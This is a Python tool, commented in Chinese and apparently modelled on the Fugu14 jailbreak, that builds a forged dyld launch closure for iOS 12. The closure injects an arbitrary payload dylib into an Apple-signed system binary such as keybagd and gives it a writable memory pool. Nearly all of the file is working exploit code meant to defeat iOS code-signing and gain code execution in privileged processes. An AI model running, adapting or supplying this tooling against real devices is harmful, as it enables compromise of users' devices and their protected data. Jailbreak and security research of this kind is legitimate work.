"""build_closure.py - 按 Fugu14 结构为指定程序生成 launch closure 文件。

用法:
  python3 build_closure.py --target /tmp/keybagd --inject /tmp/payload.dylib \
      [--out out.closure] [--dump] [--cache-file x]

说明:
  * target   = 会被放回原位置执行的那个 Apple 签名二进制（cdhash 必须与运行的一致）
  * inject   = 要注入的 dylib（我们的 payload）
  * 自定义镜像编号从 0x2000 起，与缓存镜像(0..N)区分
  * iOS 12 走经典 rebase/bind，不用 chained fixups
"""
import argparse
import os
import sys

sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), 'lib'))
import closure as C
import macho
import dsc

MAIN_IMAGE_NUM = 0x2000
POOL_IMAGE_NUM = 0x2001
PWN_IMAGE_NUM = 0x2002

CACHE_DEPS = [
    '/usr/lib/libSystem.B.dylib',
    '/usr/lib/libobjc.A.dylib',
    '/System/Library/Frameworks/CoreFoundation.framework/CoreFoundation',
    '/System/Library/Frameworks/Foundation.framework/Foundation',
]


def build(target_path, inject_path, cache=None, init_before_source=None):
    tgt = macho.load(target_path)
    pwn = macho.load(inject_path)

    cl = C.LaunchClosure()
    arr = C.ImageArray(first_image_number=MAIN_IMAGE_NUM, has_roots=False)
    cl.children.append(arr)

    # ---- 主镜像：dyld 只校验第一段可执行且 >=1 页，其余内容忽略 ----
    main_img = C.Image()
    arr.images.append(main_img)
    main_img.image_number = MAIN_IMAGE_NUM
    fl = main_img.flags
    fl.flag(C.FLAG_IS_64, 1)
    fl.flag(C.FLAG_NEVER_UNLOAD, 1)
    fl.flag(C.FLAG_IS_EXECUTABLE, 1)
    fl.flag(C.FLAG_HAS_READ_ONLY_DATA, 1)
    main_img.children.append(C.PathAndHash('Fugu12:main'))
    main_img.children.append(C.MappingInfo(0, 0))
    ds = C.DiskSegments()
    ds.add(1, 1, 5)
    main_img.children.append(ds)

    deps = C.Dependents()
    dep_nums = []
    if cache:
        for p in CACHE_DEPS:
            n = cache.index_of_path(p)
            if n is not None:
                deps.add(n)
                dep_nums.append((p, n))
    deps.add(PWN_IMAGE_NUM)
    deps.add(POOL_IMAGE_NUM)
    main_img.children.append(deps)

    # ---- 注入镜像 ----
    pwn_img = C.Image()
    arr.images.append(pwn_img)
    pwn_img.image_number = PWN_IMAGE_NUM
    pf = pwn_img.flags
    pf.flag(C.FLAG_IS_64, 1)
    pf.flag(C.FLAG_IS_DYLIB, 1)
    pf.flag(C.FLAG_NEVER_UNLOAD, 1)
    pf.flag(C.FLAG_HAS_READ_ONLY_DATA, 1)
    pwn_img.children.append(C.PathAndHash(pwn.install_name or inject_path))

    cd = pwn.cdhash()
    if cd:
        pwn_img.children.append(C.CDHashEntry(cd))
    if pwn.uuid:
        pwn_img.children.append(C.ImageUUID(pwn.uuid))
    pwn_img.children.append(C.CodeSignatureLocation(pwn.code_sign_off, pwn.code_sign_size))
    pwn_img.children.append(C.MappingInfo(pwn.page_count(), 0))

    pds = C.DiskSegments()
    for s in pwn.segments:
        if s.filesize == 0 and s.vmsize == 0:
            continue
        pds.add(s.filesize // 0x1000, s.vmsize // 0x1000, s.initprot & 7)
    pwn_img.children.append(pds)

    pdeps = C.Dependents()
    for p in CACHE_DEPS:
        n = cache.index_of_path(p) if cache else None
        if n is not None:
            pdeps.add(n)
    pwn_img.children.append(pdeps)
    pwn_img.children.append(C.BindFixups([]))

    # ---- 空镜像：给 payload 提供可写内存池 ----
    pool_img = C.Image()
    arr.images.append(pool_img)
    pool_img.image_number = POOL_IMAGE_NUM
    pf2 = pool_img.flags
    pf2.flag(C.FLAG_IS_64, 1)
    pf2.flag(C.FLAG_IS_DYLIB, 1)
    pf2.flag(C.FLAG_NEVER_UNLOAD, 1)
    pool_img.children.append(C.PathAndHash('/usr/lib/dyld'))
    pool_img.children.append(C.MappingInfo(64, 0))
    pds2 = C.DiskSegments()
    pds2.add(64, 64, 3)
    pool_img.children.append(pds2)
    pool_img.children.append(C.InitBefores([]))
    pool_img.children.append(C.Dependents([(MAIN_IMAGE_NUM, 0)]))

    # ---- 闭包级条目 ----
    if cache:
        cl.children.append(C.DyldUUID(cache.uuid))
    flags = C.ClosureFlags()
    flags.init_image_count = 500
    cl.children.append(flags)
    if cache:
        libsys = cache.index_of_path('/usr/lib/libSystem.B.dylib')
        if libsys is not None:
            cl.children.append(C.LibSystemNumber(libsys))
    cl.children.append(C.LibDyldEntry(C.target_rebase()))
    cl.top_image_number = MAIN_IMAGE_NUM
    cl.children.append(C.MainEntry(C.target_image(MAIN_IMAGE_NUM, 0)))
    cl.children.append(C.MissingFiles([]))

    return cl


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument('--target', required=True)
    ap.add_argument('--inject', required=True)
    ap.add_argument('--out', default='out.closure')
    ap.add_argument('--cache-file', default=None)
    ap.add_argument('--index', default=None, help='cache_paths.json 路径索引，避免逐条远程读取')
    ap.add_argument('--dump', action='store_true')
    ap.add_argument('--no-cache', action='store_true', help='不连设备，跳过缓存依赖解析')
    args = ap.parse_args()

    cache = None if args.no_cache else dsc.SharedCache(args.cache_file)
    if cache is not None and args.index:
        import json
        table = json.load(open(args.index))
        cache.index_of_path = lambda p: table.get(p)
        print(f"使用路径索引 {args.index}（{len(table)} 条）")
    cl = build(args.target, args.inject, cache)

    data = cl.emit()
    # 往返校验：解析回来必须字节一致
    again = C.parse(data)
    if again.emit() != data:
        print("!! 往返校验失败：emit/parse 不一致", file=sys.stderr)
        return 1

    with open(args.out, 'wb') as f:
        f.write(data)
    print(f"closure 已生成: {args.out}  ({len(data)} 字节，往返校验通过)")
    if args.dump:
        print(C.dump(C.parse(data)))
    return 0


if __name__ == '__main__':
    sys.exit(main())
